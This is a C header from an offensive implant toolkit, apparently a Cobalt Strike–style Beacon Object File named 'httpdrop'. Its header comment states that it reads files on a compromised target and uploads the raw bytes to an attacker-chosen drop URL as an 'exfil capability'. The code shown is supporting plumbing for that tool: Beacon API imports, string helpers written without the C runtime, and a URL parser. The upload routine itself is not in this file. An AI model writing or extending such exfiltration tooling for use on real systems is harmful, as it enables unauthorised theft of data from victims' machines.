/* bofdefs.h — portable BOF declarations for the httpdrop exfil BOF.
 *
 * httpdrop reads a file ON THE TARGET and PUTs its bytes to an HTTPS (or HTTP)
 * drop URL — the low-footprint tier of the exfil capability. It mirrors the wire
 * behaviour of the pure-Go `exfil` command (Content-Type: application/octet-stream,
 * X-Egress-Auth gate header, X-Drop-Name object hint), but WITHOUT the PSK seal:
 * the BOF always uploads raw bytes (documented rest-gap — use `exfil` for a sealed
 * body). See README.md for the platform/TLS honesty matrix.
 *
 * Symbol-resolution models (identical to the other Raccoon's Den BOFs):
 *   Windows (COFF): __declspec(dllimport) => __imp_<LIB>$<Func>, resolved by the
 *   loader via LoadLibraryA + GetProcAddress. WinHTTP gives TLS with no linked crypto.
 *   POSIX (ELF/Mach-O): undefined externs resolve against the Beacon API then
 *   dlsym(RTLD_DEFAULT) (libc). libssl is NOT loaded in the rascal, so the BOF
 *   dlopen()'s it at runtime for the TLS handshake.
 */
#ifndef HTTPDROP_BOFDEFS_H
#define HTTPDROP_BOFDEFS_H

#ifdef _WIN32
#  define BEACON_IMPORT __declspec(dllimport)
#  define WINBOF_IMPORT __declspec(dllimport)
#else
#  define BEACON_IMPORT
#  define WINBOF_IMPORT
#endif

/* ---- Beacon API (subset) ------------------------------------------------- */

typedef struct {
    char *original;
    char *buffer;
    int   length;
    int   size;
} datap;

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

BEACON_IMPORT void  BeaconDataParse(datap *parser, char *buffer, int size);
BEACON_IMPORT char *BeaconDataExtract(datap *parser, int *size);
BEACON_IMPORT void  BeaconPrintf(int type, const char *fmt, ...);
BEACON_IMPORT void  BeaconOutput(int type, const char *data, int len);

/* ---- freestanding helpers (no CRT) --------------------------------------- */

static void b_memset(void *dst, int c, unsigned long n) {
    unsigned char *d = (unsigned char *)dst;
    while (n--) *d++ = (unsigned char)c;
}
static void b_memcpy(void *dst, const void *src, unsigned long n) {
    unsigned char *d = (unsigned char *)dst;
    const unsigned char *s = (const unsigned char *)src;
    while (n--) *d++ = *s++;
}
static unsigned long b_strlen(const char *s) {
    const char *p = s;
    while (p && *p) p++;
    return s ? (unsigned long)(p - s) : 0;
}
static void b_strcpy(char *dst, const char *src) {
    while (src && *src) *dst++ = *src++;
    *dst = 0;
}
/* Append src to dst (which must have room); returns new end pointer. */
static char *b_append(char *dst, const char *src) {
    while (src && *src) *dst++ = *src++;
    *dst = 0;
    return dst;
}
/* Minimal unsigned->decimal, writes into buf (>=21 bytes), returns buf. */
static char *b_utoa(unsigned long long v, char *buf) {
    char tmp[24];
    int i = 0;
    if (v == 0) { buf[0] = '0'; buf[1] = 0; return buf; }
    while (v) { tmp[i++] = (char)('0' + (v % 10)); v /= 10; }
    int j = 0;
    while (i) buf[j++] = tmp[--i];
    buf[j] = 0;
    return buf;
}
static int b_atoi(const char *s) {
    int v = 0;
    if (!s) return 0;
    while (*s >= '0' && *s <= '9') { v = v * 10 + (*s - '0'); s++; }
    return v;
}

/* ---- URL parsing (shared) ------------------------------------------------
 * Split "scheme://host[:port]/path" into pieces. Writes NUL-terminated host and
 * path into caller buffers; sets *https (1 for https) and *port (default 443/80).
 * Returns 0 on success, -1 on malformed input.
 */
static int url_parse(const char *url, char *host, unsigned long hostcap,
                     int *https, int *port, char *path, unsigned long pathcap) {
    const char *p = url;
    int isHttps;
    if (b_strlen(url) < 8) return -1;
    if (url[0]=='h'&&url[1]=='t'&&url[2]=='t'&&url[3]=='p'&&url[4]=='s'&&url[5]==':'&&url[6]=='/'&&url[7]=='/') {
        isHttps = 1; p = url + 8;
    } else if (url[0]=='h'&&url[1]=='t'&&url[2]=='t'&&url[3]=='p'&&url[4]==':'&&url[5]=='/'&&url[6]=='/') {
        isHttps = 0; p = url + 7;
    } else {
        return -1;
    }
    /* host[:port] up to '/' or end */
    unsigned long hi = 0;
    const char *portStart = 0;
    while (*p && *p != '/') {
        if (*p == ':') { portStart = p + 1; }
        else if (!portStart) {
            if (hi + 1 >= hostcap) return -1;
            host[hi++] = *p;
        }
        p++;
    }
    host[hi] = 0;
    if (hi == 0) return -1;

    int prt = isHttps ? 443 : 80;
    if (portStart) {
        int v = b_atoi(portStart);
        if (v > 0 && v <= 65535) prt = v;
    }

    /* path is the remainder (starting at '/'), default "/" */
    unsigned long pi = 0;
    if (*p != '/') { path[pi++] = '/'; }
    while (*p) {
        if (pi + 1 >= pathcap) return -1;
        path[pi++] = *p++;
    }
    if (pi == 0) path[pi++] = '/';
    path[pi] = 0;

    *https = isHttps;
    *port = prt;
    return 0;
}

/* basename of a path (handles / and \), used when X-Drop-Name is empty. */
static const char *base_name(const char *p) {
    const char *b = p;
    for (const char *q = p; q && *q; q++) {
        if (*q == '/' || *q == '\\') b = q + 1;
    }
    return (b && *b) ? b : "drop.bin";
}

#endif /* HTTPDROP_BOFDEFS_H */
